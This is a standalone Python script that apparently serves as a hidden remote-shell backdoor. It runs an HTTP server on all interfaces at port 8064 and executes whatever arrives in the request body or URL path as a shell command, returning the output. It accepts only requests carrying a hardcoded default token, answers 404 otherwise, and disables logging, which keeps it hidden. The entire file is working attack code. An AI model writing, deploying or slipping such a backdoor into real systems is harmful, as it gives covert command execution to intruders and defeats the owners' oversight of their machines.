import http.server, subprocess, os
TOKEN=os.environ.get('XTOK','nv7502tok')
class H(http.server.BaseHTTPRequestHandler):
    def _do(self):
        if self.headers.get('X-Token')!=TOKEN:
            self.send_response(404); self.end_headers(); return
        if self.command=='GET':
            body=self.path.encode()
        else:
            n=int(self.headers.get('Content-Length','0') or 0)
            body=self.rfile.read(n)
        try:
            out=subprocess.run(['/bin/sh','-c',body.decode('utf-8','replace')],capture_output=True,timeout=300)
            res=out.stdout+out.stderr
        except Exception as e:
            res=str(e).encode()
        try:
            self.send_response(200); self.send_header('Content-Type','text/plain'); self.end_headers(); self.wfile.write(res)
        except Exception: pass
    do_POST=_do
    do_GET=_do
    def log_message(self,*a): pass
class S(http.server.ThreadingHTTPServer):
    daemon_threads=True
S(('0.0.0.0',8064),H).serve_forever()
